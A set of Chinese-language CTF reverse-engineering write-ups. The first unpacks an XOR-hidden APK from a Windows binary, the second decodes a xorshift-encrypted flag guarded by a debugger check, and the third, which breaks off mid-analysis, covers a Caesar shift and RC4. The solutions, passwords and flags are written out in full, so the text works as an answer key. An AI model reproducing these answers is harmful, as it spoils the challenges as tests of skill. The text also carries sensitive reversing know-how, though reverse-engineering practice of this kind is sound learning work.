执行 ​`file`​ 后先确认 ​`exe` 是 Windows 64 位 GUI 程序，文件里没有直接可读的 flag。

```shell
$ file exe && sha256sum exe && strings -a -n 4 exe | head -200
exe: PE32+ executable (GUI) x86-64, 7 sections
9e409001402d0915f77ad3a416307ca09ec4d5c282f03e516535f1ec1ba32a7e  exe
!This program cannot be run in DOS mode.
Rich2
.text
.rdata
.data
.pdata
.fptable
.rsrc
.reloc
```

节表显示 ​`.text`​ 从文件偏移 ​`0x400`​ 开始，​`.rdata`​ 的文件偏移是 ​`0x13800`​，​`.rsrc`​ 的文件偏移是 ​`0x32600`。导入表只有窗口和文件相关 API，说明程序会弹出窗口并在本地释放数据，下一步看资源和入口函数。

```shell
$ objdump -h exe
  0 .text         00013310 0000000140001000 0000000140001000 00000400  2**4
  1 .rdata        0001cd6c 0000000140015000 0000000140015000 00013800  2**4
  2 .data         00000c00 0000000140032000 0000000140032000 00030600  2**4
  3 .pdata        000011d0 0000000140034000 0000000140034000 00031200  2**2
  4 .fptable      00000100 0000000140036000 0000000140036000 00032400  2**2
  5 .rsrc         00012598 0000000140037000 0000000140037000 00032600  2**2
  6 .reloc        00000690 000000014004a000 000000014004a000 00044c00  2**2

$ objdump -p exe | awk '/DLL Name|vma:|ordinal\/name table|^\t/{print}' | head -200
	DLL Name: USER32.dll
	00015258  <none>  00f7  EndDialog
	00015260  <none>  0298  MessageBoxW
	00015270  <none>  0158  GetDlgItemTextW
	DLL Name: KERNEL32.dll
	00015038  <none>  00e5  CreateFileW
	00015040  <none>  065f  WriteFile
	00015058  <none>  037f  HeapFree
```

`rizin`​ 的 PE 信息显示入口是 ​`entry0`​，子系统是 Windows GUI，编译器标记为 ​`Linker 14.44`​。资源目录里有一个对话框和一块大小为 ​`74713`​ 字节的 ​`RCDATA`，资源本身比普通窗口资源更像被释放的第二阶段文件。

```shell
$ rizin -A -qqc 'iI;ii;afl' exe
arch     x86
bintype  pe
bits     64
class    PE32+
compiled Thu Jun 18 02:22:47 2026 UTC+8
machine  AMD 64
os       windows
subsys   Windows GUI
0x140001a38   entry0

$ rizin -A -qqc 'iR' exe
Resource 0
  name: 1000
  vaddr: 0x1400370a0
  size: 280
  type: DIALOG
Resource 1
  name: 2000
  vaddr: 0x1400371b8
  size: 73.0K
  type: RCDATA

$ wrestool -l exe
--type=5 --name=1000 --language=1033 [type=dialog offset=0x370a0 size=280]
--type=10 --name=2000 --language=1033 [type=rcdata offset=0x371b8 size=74713]
```

资源可以直接导出，但导出的 ​`RCDATA`​ 不是最终载荷。入口附近的函数 ​`fcn.140001150`​ 把 ​`.rdata`​ 中从虚拟地址 ​`0x140015360`​ 开始的 ​`0x123d9`​ 字节逐字节异或 ​`0x37`​，然后申请同样大小的堆空间并写入当前目录。由于 ​`.rdata`​ 的原始文件偏移是 ​`0x13800`​，这段数据的文件偏移是 ​`0x13800 + (0x140015360 - 0x140015000) = 0x13b60`。

```asm
0x1400011e3      lea    rdx, str.g_437777_7
0x1400011ed      sub    rdx, rbx
0x1400011f3      mov    al, byte [rdx + rcx]
0x1400011f6      xor    al, 0x37
0x1400011f8      mov    byte [rcx], al
0x1400011fa      inc    rcx
0x1400011fd      sub    r8, 1
0x140001201      jne    0x1400011f3
```

按这段偏移和长度还原后，文件头变成 ​`PK`​，​`file`​ 识别为 Android APK。字符串里出现了 ​`Java_com_tao_ersheng_MainActivity_verifyPassword`​、​`Java_com_tao_ersheng_MainActivity_getSalt1`​ 和两个架构的 ​`libsheng.so`，所以真正的口令校验在 APK 的 Native 库里。

```shell
$ wrestool -x -R -t 10 -n 2000 exe > res.bin && wrestool -x -R -t 5 -n 1000 exe > dialog.bin && file res.bin dialog.bin
res.bin:    data
dialog.bin: data

$ python3 - <<'PY'
from pathlib import Path
b=Path('exe').read_bytes()
off=0x13b60
n=0x123d9
x=bytes(c^0x37 for c in b[off:off+n])
Path('stage.bin').write_bytes(x)
print('offset',hex(off),'length',len(x),'head',x[:64].hex())
print(x[:256])
PY
offset 0x13b60 length 74713 head 504b030400000000080021082102f4e4fb373400000038000000390000004d4554412d494e462f636f6d2f616e64726f69642f6275696c642f677261646c652f
b'PK\x03\x04\x00\x00\x00\x00\x08\x00!\x08!\x02\xf4\xe4\xfb74\x00\x00\x008\x00\x00\x009\x00\x00\x00META-INF/com/android/build/gradle/app-metadata.properties'

$ file stage.bin
stage.bin: Android package (APK), with gradle app-metadata.properties, with APK Signing Block

$ unzip -l stage.bin
Archive:  stage.bin
  Length      Date    Time    Name
---------  ---------- -----   ----
       56  1981-01-01 01:01   META-INF/com/android/build/gradle/app-metadata.properties
     2532  1981-01-01 01:01   classes.dex
     4648  1981-01-01 01:01   lib/arm64-v8a/libsheng.so
     3360  1981-01-01 01:01   lib/armeabi-v7a/libsheng.so
     4616  1981-01-01 01:01   lib/x86_64/libsheng.so
       60  1981-01-01 01:01   assets/tao.dat
     2428  1981-01-01 01:01   AndroidManifest.xml
     9840  1981-01-01 01:01   classes2.dex
     1202  1981-01-01 01:01   META-INF/ANDROIDD.SF
     1167  1981-01-01 01:01   META-INF/ANDROIDD.RSA
     1075  1981-01-01 01:01   META-INF/MANIFEST.MF
---------  ---------- -----   ----
    36216                     14 files
```

`apktool`​ 解包后，​`strings.xml`​ 里的四段十六进制字符串就是 Java 层收集的 ​`salt2`​。拼接得到 ​`50624b4730bc8844cb8042cfb792f316`，这一步只取资源里的字节，没有把界面文字混进摘要。

```shell
$ apktool d -f -o "$PWD/apktool_out" "$PWD/stage.bin" 2>&1
I: Using Apktool 2.7.0-dirty on stage.bin
I: Loading resource table...
I: Decoding AndroidManifest.xml with resources...
I: Baksmaling classes.dex...
I: Baksmaling classes2.dex...
I: Copying assets and libs...
I: Copying unknown files...
I: Copying original files...

$ sed -n '1,240p' apktool_out/res/values/strings.xml
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_motto_1">50624b47</string>
    <string name="app_motto_2">30bc8844</string>
    <string name="app_motto_3">cb8042cf</string>
    <string name="app_motto_4">b792f316</string>
    <string name="app_name">一生二</string>
    <string name="btn_enter">感悟</string>
    <string name="error_wrong">道法未通</string>
    <string name="hint_password">悟道之言</string>
</resources>
```

```shell
$ rizin -A -qqc 'iI;ii;afl;izz' apk/lib/x86_64/libsheng.so
arch     x86
bintype  elf
bits     64
compiler Android (8490178, based on r450784d) clang version 14.0.6
machine  AMD x86-64 architecture
os       android
0x0000074c   sym.Java_com_tao_ersheng_MainActivity_verifyPassword
0x0000088c   sym.Java_com_tao_ersheng_MainActivity_getSalt1
```

`verifyPassword`​ 的第二个 JNI 参数是 ​`jstring`​，函数先调用 ​`GetStringUTFChars`​ 和 ​`GetStringUTFLength`​，长度必须是 ​`0xd`​。随后它把三组固定字节异或成 13 字节结果，再和输入逐字节异或累积；累积值为 0 才返回真。按汇编还原成 C 形式如下，​`rodata` 是函数取到的 13 字节常量。

```c
JNIEXPORT jboolean JNICALL verifyPassword(JNIEnv *env, jobject thiz, jstring value) {
    if (value == NULL) {
        return JNI_FALSE;
    }
    const unsigned char *input = (const unsigned char *)(*env)->GetStringUTFChars(env, value, 0);
    if (input == NULL) {
        return JNI_FALSE;
    }
    if ((*env)->GetStringUTFLength(env, value) != 0xd) {
        (*env)->ReleaseStringUTFChars(env, value, (const char *)input);
        return JNI_FALSE;
    }
    const unsigned char a[13] = {0x15,0xe1,0x48,0x44,0x11,0x13,0xa8,0x71,0xa2,0x11,0x9b,0xac,0xa6};
    const unsigned char rodata[13] = {0x3f,0x8c,0x88,0x07,0xe7,0x04,0x92,0xa7,0x8c,0x7c,0x5b,0xeb,0x4d};
    const unsigned char key[8] = {0x59,0x0c,0xae,0x30,0x9e,0x72,0x54,0xb1};
    unsigned char expected[13];
    int diff = 0;
    for (int i = 0; i < 13; i++) {
        expected[i] = a[i] ^ rodata[i] ^ key[i & 7];
        diff |= expected[i] ^ input[i];
    }
    (*env)->ReleaseStringUTFChars(env, value, (const char *)input);
    return diff == 0;
}

JNIEXPORT jbyteArray JNICALL getSalt1(JNIEnv *env, jobject thiz) {
    const unsigned char salt[8] = {0x45,0xdc,0xae,0x87,0x24,0xaf,0x9d,0x4d};
    jbyteArray result = (*env)->NewByteArray(env, 8);
    (*env)->SetByteArrayRegion(env, result, 0, 8, (const jbyte *)salt);
    return result;
}
```

对应的 ​`verifyPassword`​ 汇编确认了长度比较、常量装载、异或循环和最终比较的位置。​`0x7c0`​ 到 ​`0x7ce`​ 装入第一组 13 字节，​`0x7d2`​ 到 ​`0x7dc`​ 装入 8 字节循环 key，​`0x7ec`​ 取 ​`.rodata`​，循环从 ​`0x7f3`​ 到 ​`0x821`​，比较循环从 ​`0x82c`​ 到 ​`0x83f`。

```shell
$ objdump -d -M intel --start-address=0x74c --stop-address=0x90d apk/lib/x86_64/libsheng.so
000000000000074c <Java_com_tao_ersheng_MainActivity_verifyPassword@@Base>:
 782: ff 90 48 05 00 00     call   QWORD PTR [rax+0x548]
 79d: ff 90 40 05 00 00     call   QWORD PTR [rax+0x540]
 7a3: 83 f8 0d              cmp    eax,0xd
 7b9: 48 b8 15 e1 48 44 11  movabs rax,0x71a813114448e115
 7c7: c7 45 c8 a2 11 9b ac  mov    DWORD PTR [rbp-0x38],0xac9b11a2
 7ce: c6 45 cc a6           mov    BYTE PTR [rbp-0x34],0xa6
 7d2: 48 b8 59 0c ae 30 9e  movabs rax,0xb154729e30ae0c59
 7e2: 49 b9 c5 4e ec c4 4e  movabs r9,0x4ec4ec4ec4ec4ec5
 7ec: 48 8d 35 75 fd ff ff  lea    rsi,[rip+0xfffffffffffffd75]
 808: 8a 04 01              mov    al,BYTE PTR [rcx+rax*1]
 80b: 32 04 31              xor    al,BYTE PTR [rcx+rsi*1]
 813: 32 44 15 b0           xor    al,BYTE PTR [rbp+rdx*1-0x50]
 817: 88 04 0f              mov    BYTE PTR [rdi+rcx*1],al
 823: c7 45 c0 00 00 00 00  mov    DWORD PTR [rbp-0x40],0x0
 82f: 32 0c 03              xor    cl,BYTE PTR [rbx+rax*1]
 841: 83 7d c0 00           cmp    DWORD PTR [rbp-0x40],0x0
 845: 41 0f 94 c4           sete   r12b

000000000000088c <Java_com_tao_ersheng_MainActivity_getSalt1@@Base>:
 8a4: 48 b8 45 dc ae 87 24  movabs rax,0x4d9daf2487aedc45
 8b5: be 08 00 00 00        mov    esi,0x8
 8db: ff 90 80 06 00 00     call   QWORD PTR [rax+0x680]
```

用三组字节计算出输入是 ​`sanshengwanwu`​，正好是 13 字节。Native 返回的 ​`salt1`​ 是 ​`45dcae8724af9d4d`​，再与前面得到的 ​`salt2` 一起进入 Java 层的 SHA-256。

```shell
$ jadx -q -d "$PWD/decomp2" "$PWD/apk/classes2.dex"
$ sed -n '1,260p' decomp2/sources/com/tao/ersheng/MainActivity.java
```

`MainActivity`​ 的调用关系是按钮取出输入，先调用 ​`verifyPassword(input)`​，成功后进入 ​`generateImage(input)`​。该函数把 ​`password.getBytes("UTF-8")`​、​`salt1`​ 和 ​`salt2`​ 依次喂给 SHA-256，随后调用 ​`decryptTaoDat(key)`​。解密函数先检查 ​`tao.dat` 的前四字节，再用小端 counter 每 32 字节生成一次 SHA-256 keystream。

```java
private byte[] decryptTaoDat(byte[] key) throws Exception {
    char c;
    InputStream is = getAssets().open("tao.dat");
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    byte[] buf = new byte[4096];
    while (true) {
        int n = is.read(buf);
        c = 0;
        if (n == -1) {
            break;
        }
        bos.write(buf, 0, n);
    }
    is.close();
    byte[] data = bos.toByteArray();
    if (data.length < 5) {
        return null;
    }
    int magic = (data[0] & 255) | ((data[1] & 255) << 8) | ((data[2] & 255) << 16) | ((data[3] & 255) << 24);
    if (magic != -636560882) {
        return null;
    }
    int i = 4;
    byte[] encrypted = new byte[data.length - 4];
    System.arraycopy(data, 4, encrypted, 0, encrypted.length);
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    byte[] decrypted = new byte[encrypted.length];
    int i2 = 0;
    while (i2 < encrypted.length) {
        int counter = i2 / 32;
        md.reset();
        md.update(key);
        byte[] bArr = new byte[i];
        bArr[c] = (byte) counter;
        bArr[1] = (byte) (counter >> 8);
        bArr[2] = (byte) (counter >> 16);
        bArr[3] = (byte) (counter >> 24);
        md.update(bArr);
        byte[] keystream = md.digest();
        int blockLen = Math.min(32, encrypted.length - i2);
        int j = 0;
        while (j < blockLen) {
            decrypted[i2 + j] = (byte) (encrypted[i2 + j] ^ keystream[j]);
            j++;
        }
        i2 += 32;
        i = 4;
    }
    return decrypted;
}
```

`tao.dat`​ 的 magic 是 ​`0eda0eda`​，按小端解释为 ​`-636560882`​，所以 Java 层会继续解密。密钥计算结果是 ​`08e92ccc88a477dffb73cce2c8724e0f9ff72bb85751f94724ccd29b7a26d54f`​，解密结果第一个字节是 ​`0x2e`，表示后面 flag 长度为 46。

```shell
$ xxd -g1 apk/assets/tao.dat
00000000: 0e da 0e da 95 bc 0f fb 7f ca 6b 94 9e 63 09 1e  ..........k..c..
00000010: 6a ef ec f6 d0 8f a6 e8 a2 aa 4b ef 40 08 d3 76  j.........K.@..v
00000020: 82 9d 45 45 e3 de 95 c3 20 11 36 16 16 a9 3d 4c  ..EE.... .6...=L
00000030: 99 6f 99 9a 46 8a 5e da 98 7c 15 96              .o..F.^..|..
```

```python
from pathlib import Path
import hashlib, struct
const=bytes.fromhex('15e148441113a871a2119baca6')
ro=bytes.fromhex('3f8c8807e70492a78c7c5beb4d')
key=bytes.fromhex('590cae309e7254b1')
pw=bytes(c^r^key[i&7] for i,(c,r) in enumerate(zip(const,ro)))
print('password bytes:',pw.hex())
print('password repr:',repr(pw))
salt1=bytes.fromhex('45dcae8724af9d4d')
salt2=bytes.fromhex('50624b4730bc8844cb8042cfb792f316')
sha=hashlib.sha256(pw+salt1+salt2).digest()
print('key:',sha.hex())
data=Path('apk/assets/tao.dat').read_bytes()
print('magic:',data[:4].hex(),hex(int.from_bytes(data[:4],'little')),struct.unpack('<i',data[:4])[0])
enc=data[4:]
out=bytearray()
for off in range(0,len(enc),32):
    ctr=off//32
    ks=hashlib.sha256(sha+ctr.to_bytes(4,'little')).digest()
    out.extend(a^b for a,b in zip(enc[off:off+32],ks))
print('decrypted:',out.hex())
ln=out[0]
print('len',ln,'flag',out[1:1+ln].decode('utf-8','replace'))
print('rest',out[1+ln:].hex())
```

```text
password bytes: 73616e7368656e6777616e7775
password repr: b'sanshengwanwu'
key: 08e92ccc88a477dffb73cce2c8724e0f9ff72bb85751f94724ccd29b7a26d54f
magic: 0eda0eda 0xda0eda0e -636560882
decrypted: 2e666c61677b7468655f74687265655f6265676574735f616c6c5f7468696e67735f6f665f7468655f776f726c647d1a1a2ed4af37e0e0e0
len 46 flag flag{the_three_begets_all_things_of_the_world}
rest 1a1a2ed4af37e0e0e0
```

最终从 ​`exe`​ 的 XOR 还原、APK 资源、Native 常量和 ​`tao.dat` 的分层校验都得到同一个结果，最后一行保留 flag 本体。

flag{the_three_begets_all_things_of_the_world}

### 原神启动

目录里只有一个文件 ​`exe`，109568 字节，没有源码，也没有附带任何脚本。

```shell
$ ls -la
-rw-r--r-- 1 root root 109568 exe
$ file exe
exe: PE32+ executable (GUI) x86-64, for MS Windows, 6 sections
```

`objdump -p`​ 里 ​`Subsystem 00000002 (Windows GUI)`，说明它不解析命令行参数，也不往 stdout 写东西。flag 只可能出现在窗口控件上，先看能不能直接读到明文。

```shell
$ strings -a -n 4 exe | grep -iE "flag|genshin|password|key"
EnterCriticalSection
$ strings -a -el -n 4 exe | head -20
FLAG  =>  (debugger detected)
FLAG  =>  %s
 FLAG 
  [%s]
    [%s]
     [%s]
 %d 
 up flag 
STATIC
 Genshin Wish Simulator 
 (Intertwined Fate)
 (Pity)
```

按 ASCII 扫只命中一个 ​`EnterCriticalSection`​，​`FLAG`​ 相关文本全是 UTF-16LE，加 ​`-el`​ 才扫得出来。字符串里同时有 ​`FLAG  =>  %s`​ 和 ​`FLAG  =>  (debugger detected)`，说明程序先做反调试判断，再决定打印真 flag 还是那句提示。

顺手确认它不是托管程序。

```shell
$ objdump -p exe | sed -n '/DLL Name/p'
	DLL Name: USER32.dll
	DLL Name: GDI32.dll
	DLL Name: COMCTL32.dll
	DLL Name: KERNEL32.dll
$ objdump -p exe | grep "CLR Runtime Header"
Entry e 0000000000000000 00000000 CLR Runtime Header
```

导入表只有四个系统 DLL，​`mscoree.dll`​ 那个字符串是残留，​`CLR Runtime Header` 的 RVA 和 size 都是 0。纯原生程序，直接反汇编。

导入表只有四个系统 DLL，​`mscoree.dll`​ 那个字符串是残留，​`CLR Runtime Header` 的 RVA 和 size 都是 0。纯原生程序，直接反汇编。

```shell
$ r2 -q -c 'e scr.color=0; aaa; axt @ 0x140010510; axt @ 0x140010578' exe
fcn.140001970 0x140001b39 [STRN:r--] lea rdx, str.FLAG______debugger_detected_
fcn.140001970 0x140001bf0 [STRN:r--] lea rdx, str.FLAG______s
```

两条 xref 都落在 ​`fcn.140001970`，函数体 829 字节，比窗口过程小，flag 的生成和打印应该都在里面。

```shell
$ r2 -q -c 'e scr.color=0; e asm.bytes=false; aaa; pdf @ 0x140001970' exe
│           0x140001970      sub rsp, 0x6b8
│           0x140001989      mov edx, 0x1337c0de
│           0x14000198e      lea r9, [0x1400103e0]
│           0x140001995      xor r8d, r8d
│       ┌─> 0x1400019a0      mov eax, edx
│       ╎   0x1400019a2      shl eax, 0xd
│       ╎   0x1400019a5      xor eax, edx
│       ╎   0x1400019a7      mov ecx, eax
│       ╎   0x1400019a9      shr ecx, 0x11
│       ╎   0x1400019ac      xor ecx, eax
│       ╎   0x1400019ae      mov edx, ecx
│       ╎   0x1400019b0      shl edx, 5
│       ╎   0x1400019b3      xor edx, ecx
│       ╎   0x1400019b5      movzx eax, dl
│       ╎   0x1400019b8      xor al, byte [r9 + r8]
│       ╎   0x1400019bc      mov byte [rsp + r8 + 0x20], al
│       ╎   0x140001b15      add r8, 0xb
│       ╎   0x140001b19      cmp r8, 0x21
│       └─< 0x140001b1d      jb 0x1400019a0
│           0x140001b23      mov byte [var_41h], 0
│           0x140001b28      call qword [sym.imp.KERNEL32.dll_IsDebuggerPresent]
```

`0xd`​/​`0x11`​/​`0x5`​ 三次移位各自异或回原值，就是 xorshift32；取结果的低字节 ​`dl`​ 和 ​`0x1400103e0 + r8`​ 处的字节异或，落到栈上 ​`rsp + r8 + 0x20`​。循环体一次展开 11 个字节，​`r8 += 0xb`​，​`cmp r8, 0x21`​ 到 33 停，最后在 ​`0x41` 补一个 0。整段逻辑用 C 写出来是这样。

```c
void show_flag(void)
{
    wchar_t text[0x100];
    char buf[0x100];
    unsigned char out[34];
    unsigned int s = 0x1337c0de;
    int i = 0;

    do {
        s ^= s << 13;
        s ^= s >> 17;
        s ^= s << 5;
        out[i] = blob[i] ^ (unsigned char)(s & 0xff);
        i++;
    } while (i < 33);
    out[33] = 0;

    if (IsDebuggerPresent()) {
        SetWindowTextW(hMain, L"FLAG  =>  (debugger detected)");
        MessageBoxW(hMsg, L"检测到调试器，拒绝显示。", L"提示", 0x30);
        return;
    }

    for (i = 0; out[i]; i++)
        text[i] = out[i];

    g_printed = 1;
    wsprintfW(buf, L"FLAG  =>  %s", text);
    SetWindowTextW(hMain, buf);
    MessageBoxW(hMsg, text, L" FLAG ", 0x40);
}
```

函数没有参数，也没有输入缓冲区，flag 是常量密文和常量 seed 算出来的，跟用户输入无关。

函数没有参数，也没有输入缓冲区，flag 是常量密文和常量 seed 算出来的，跟用户输入无关。

```shell
$ r2 -q -c 'e scr.color=0; e asm.bytes=false; aaa; pd 8 @ 0x140001b93' exe
│           0x140001b91      xor eax, eax
│           0x140001b93      cmp byte [var_20h], al
│           0x140001b97      je 0x140001bbc
│     ┌───> 0x140001ba0      movsxd rdx, eax
│     ╎╎│   0x140001ba3      inc eax
│     ╎╎│   0x140001ba5      movzx ecx, byte [rsp + rdx + 0x20]
│     ╎╎│   0x140001baa      mov word [rsp + rdx*2 + 0xa0], cx
│     ╎╎│   0x140001bb2      movsxd rcx, eax
│     ╎╎│   0x140001bb5      cmp byte [rsp + rcx + 0x20], 0
```

`var_20h`​ 就是 ​`rsp + 0x20`​，解出来的 33 字节 ASCII 在这里逐字节扩成 UTF-16 放到 ​`rsp + 0xa0`​。之后 ​`cmp rcx, 0x200`​ 把宽字符长度乘 2 跟 512 比，是 ​`wsprintfW` 那个栈缓冲的边界检查。

现在要知道谁调它、什么条件才调。

```shell
$ r2 -q -c 'e scr.color=0; e asm.bytes=false; aaa; pd 18 @ 0x1400018e8' exe
            0x1400018e8      lea rdx, [0x140010504]                    ; u"%d"
            0x1400018f4      call qword [sym.imp.USER32.dll_wsprintfW]
            0x140001906      call qword [sym.imp.USER32.dll_SetWindowTextW]
            0x14000190c      mov r8d, dword [0x14001aba0]
            0x14000191f      call qword [sym.imp.USER32.dll_wsprintfW]
            0x140001931      call qword [sym.imp.USER32.dll_SetWindowTextW]
            0x140001937      cmp dword [0x14001aba0], 0x64
        ┌─< 0x14000193e      jl 0x14000194e
        │   0x140001940      cmp byte [0x14001abac], 0
       ┌──< 0x140001947      jne 0x14000194e
       ││   0x140001949      call 0x140001970
```

`0x14001aba0`​ 是抽卡次数，​`0x64`​ 就是 100；​`0x14001abac`​ 是"已经打印过"的标志。两个条件同时满足才进 ​`fcn.140001970`​，所以 flag 只弹一次。上面两段 ​`wsprintfW` 是把剩余资源和累计抽数刷到两个静态控件上。

这个计数在抽卡循环里加。

```shell
$ r2 -q -c 'e scr.color=0; e asm.bytes=false; aaa; pdf @ 0x140001680' exe
│           0x14000169b      mov r8d, dword [section..data]            ; [0x14001a000:4]=10
│           0x1400016a4      cmp r8d, ecx                              ; arg1
│       ┌─< 0x1400016a7      jge 0x140001727
│       │   0x1400016a9      lea rdx, [0x140010630]                    ; LPCWSTR ARG_1
│       │   0x1400016b5      call qword [sym.imp.USER32.dll_wsprintfW]
│       │   0x1400016cf      call qword [sym.imp.USER32.dll_SendMessageW]
│      ┌──< 0x140001722      jmp 0x14000194e
│      │└─> 0x140001727      sub r8d, ecx
│      │    0x14000172a      mov dword [section..data], r8d            ; [0x14001a000:4]=10
│     ┌───> 0x140001760      inc dword [0x14001aba0]                   ; [0x14001aba0:4]=0
│     ╎││   0x140001766      call fcn.1400056bc
│     ╎││   0x14000176b      mov ecx, dword [0x14001aba8]
│     ╎╎│   0x140001774      cmp ecx, 0x59                             ; 'Y' ; 89
```

`0x14001a000`​ 初值 10，是手里的纠缠之缘，​`arg1`​ 是这次要花的个数，不够就直接弹提示。把 ​`0x140010630`​ 按 UTF-16LE 读出来是"纠缠之缘不足！当前仅剩 %d 个。"，证实了这个判断。够就 ​`sub`​ 扣掉，然后进循环，每抽一次 ​`inc dword [0x14001aba0]`​。​`0x59`（89）那次比较是抽卡保底分支，和 flag 触发无关。

剩下的就是把密文和 seed 抄出来算一遍。

‍

```python
data = open('exe', 'rb').read()
base, off = 0x140010000, 0xe600
ct = data[off + 0x3e0: off + 0x3e0 + 33]

def xorshift32(s):
    s &= 0xffffffff
    s ^= (s << 13) & 0xffffffff
    s ^= s >> 17
    s ^= (s << 5) & 0xffffffff
    return s & 0xffffffff

s = 0x1337c0de
out = bytearray()
for b in ct:
    s = xorshift32(s)
    out.append(b ^ (s & 0xff))
print(out.decode())
```

`.rdata`​ 的文件偏移是 ​`0xe600`​，虚拟地址 ​`0x140010000`​，所以 ​`0x1400103e0`​ 对应文件里的 ​`0xe600 + 0x3e0`​。密文头 8 个字节是 ​`2e 11 65 60 4f d1 ab ed`，跑完脚本直接出结果。

```text
flag{G3n5h1n_W15h_100_Pu115_P1ty}
```

长度 33，跟循环次数对得上，​`flag{`​ 开头 ​`}` 结尾，中间是 leet 化的 "Genshin Wish 100 Pulls Pity"。

最后确认没有第二条打印路径，免得这串是障眼法。

```shell
$ r2 -q -c 'e scr.color=0; aaa; axt @ 0x1400103e0; axt @ 0x1400105ae; axt @ 0x1400105c0; /ad 0x1337c0de' exe
fcn.140001970 0x14000198e [DATA:r--] lea r9, [0x1400103e0]
fcn.140001970 0x140001c93 [DATA:r--] lea r8, [0x1400105c0]
0x140001989           badec03713  mov edx, 0x1337c0de
```

密文地址和 seed 各只有一处引用，都在 ​`fcn.140001970`​ 里；​`0x1400105c0`​ 只是同一函数里 ​`MessageBoxW`​ 的标题串；​`0x1400105ae`​ 那条 ​`FLAG` 没有任何 xref。没有第二份密文，也没有第二条解密路径。

`IsDebuggerPresent`​ 只挡在 ​`0x140001b30` 的分支上，命中就弹"检测到调试器，拒绝显示。"然后返回，不碰前面的解密。所以整个题不需要绕过反调试，也不需要真的在界面里抽满 100 次，静态算出密文就够了。

flag{G3n5h1n_W15h_100_Pu115_P1ty}

### 一半一半

exe 是一个 69632 字节的文件，file 认出是 64 位 Windows 控制台程序，10 个区段。

```shell
$ file halfhalf.exe
halfhalf.exe: PE32+ executable (console) x86-64, for MS Windows, 10 sections
```

先 strings 过一遍。中文串是 GBK 编码，在 ​`0xa210`​ 和 ​`0xa520`​ 各有一条：​`请输入密钥向后偏移三位：`​、​`最终提交flag为左一半和右一半拼在一起的样子`​。ASCII 里最扎眼的几个词是 ​`google`​、​`input`​、​`hide`​、​`real`​、​`target`​、​`ciphertext`​，​`google`​ 很像密钥，​`target`​ 和 ​`ciphertext` 说明程序里存着密文和校验目标。

```shell
$ strings -n 4 halfhalf.exe
google
input
hide
real
target
ciphertext
%d
%s
[%02X]
```

想直接跑起来看输出，wine 加载失败，报缺 ​`VCRUNTIME140D.dll`​ 和 ​`ucrtbased.dll`，这是调试版 CRT 的发布残留，本机补不齐，转纯静态分析。

r2 载入做 ​`aaa`​，入口点 ​`0x140011299`​，主逻辑在 ​`fcn.140011294`​。顺着交叉引用往下走，​`fcn.140011294`​ 调了 ​`fcn.1400112da`​，后者在 ​`0x140011df4`​ 和 ​`0x140011de6`​ 分别调 ​`fcn.140011055`​ 和 ​`fcn.1400110be`，这两个就是左右两半的处理函数。

先看右半 ​`fcn.140011055`​，实体在 ​`0x140011b40`​。开头把 ​`0x14001c298`​ 处的 8 字节 ​`lv_ixq}`​ 拷进局部变量 ​`var_8h`​，​`0x14001c298:8=0x7d7178695f766c`​，小端还原就是 ​`lv_ixq}`​。然后 ​`scanf("%s")`​ 读输入到 ​`var_48h`​，先比长度，再逐字符做变换后和 ​`lv_ixq}` 对比。

```shell
$ r2 -q -e bin.relocs.apply=true -c 'aaa; pdr @ 0x140011055' halfhalf.exe
0x140011b7e  mov rax, qword [0x14001c298]
0x140011b85  mov qword [var_8h], rax
0x140011bc7  call fcn.140011186             ; strlen
0x140011bd2  cmp dword [var_74h], eax       ; 长度相等才继续
0x140011bb6  lea rcx, [0x14001c2c8]         ; "%s"
0x140011c1f  movzx eax, byte [rbp + rax + 0x48]
0x140011c45  call qword [sym.imp.ucrtbased.dll_isalpha]
0x140011c4b  test eax, eax
0x140011c56  add eax, 3                     ; 字母就 +3
0x140011c61  movzx eax, byte [c]            ; 非字母原样
0x140011c7c  cmp eax, ecx                   ; 和 target 同下标比
```

变换规则很明确：​`isalpha`​ 为真就 ​`c + 3`​，否则原样，结果要等于 ​`lv_ixq}`​。所以右半输入就是每个字母减 3 的 ​`is_fun}`​，​`l-3=i`​、​`v-3=s`​、​`_-3=_`​、​`i-3=f`​、​`x-3=u`​、​`q-3=n`​、​`}-3=}`。这一步可以直接用脚本回验。

再看左半 ​`fcn.1400110be`​，实体在 ​`0x140011840`​。它把 ​`google`​ 连结尾零共 7 字节拷进 ​`var_38h`​ 当密钥缓冲，然后在栈上 ​`rbp+0x68`​ 处一个字节一个字节写下 9 个立即数：​`5d f6 d8 7a 2a 59 76 94 6c`​，长度 9 存进 ​`var_94h`​，最后调 ​`fcn.14001119f(密钥, 密文, 9)`。

```shell
$ r2 -q -e bin.relocs.apply=true -c 'aaa; pdr @ 0x1400110be' halfhalf.exe
0x140011893  lea rcx, [str.google]
0x1400118a0  mov ecx, 7
0x1400118a5  rep movsb byte [rdi], byte [rsi]
0x1400118b7  mov byte [c], 0x5d
0x1400118bb  mov byte [var_69h], 0xf6
0x1400118bf  mov byte [var_6ah], 0xd8
0x1400118c3  mov byte [var_6bh], 0x7a
0x1400118c7  mov byte [var_6ch], 0x2a
0x1400118cb  mov byte [var_6dh], 0x59
0x1400118cf  mov byte [var_6eh], 0x76
0x1400118d3  mov byte [var_6fh], 0x94
0x1400118d7  mov byte [var_70h], 0x6c
0x1400118db  mov dword [var_94h], 9
0x14001192f  call fcn.14001119f
```

`fcn.14001119f`​ 在 ​`0x140012240`​，先清 256 字节的 S 盒，​`strlen`​ 拿密钥长度，再依次调 ​`fcn.1400112e4`​ 和 ​`fcn.140011352`​。​`fcn.1400112e4`​ 在 ​`0x140012360`​，循环体是 ​`S[i]=i`​ 初排，然后 ​`j=(j+S[i]+key[i%len])%256`​ 交换 ​`S[i]`​、​`S[j]`​，​`i%len`​ 是 ​`idiv var_18h`​ 取余实现的。​`fcn.140011352`​ 在 ​`0x140012080`​，循环体是 ​`i=(i+1)%256`​、​`j=(j+S[i])%256`​、交换、​`out[k]=in[k]^S[(S[i]+S[j])%256]`​。两段拼起来就是标准 RC4 的 KSA 加 PRGA，明文异或落盘在 ​`0x1400121bb`​ 的 ​`xor eax, ecx`。

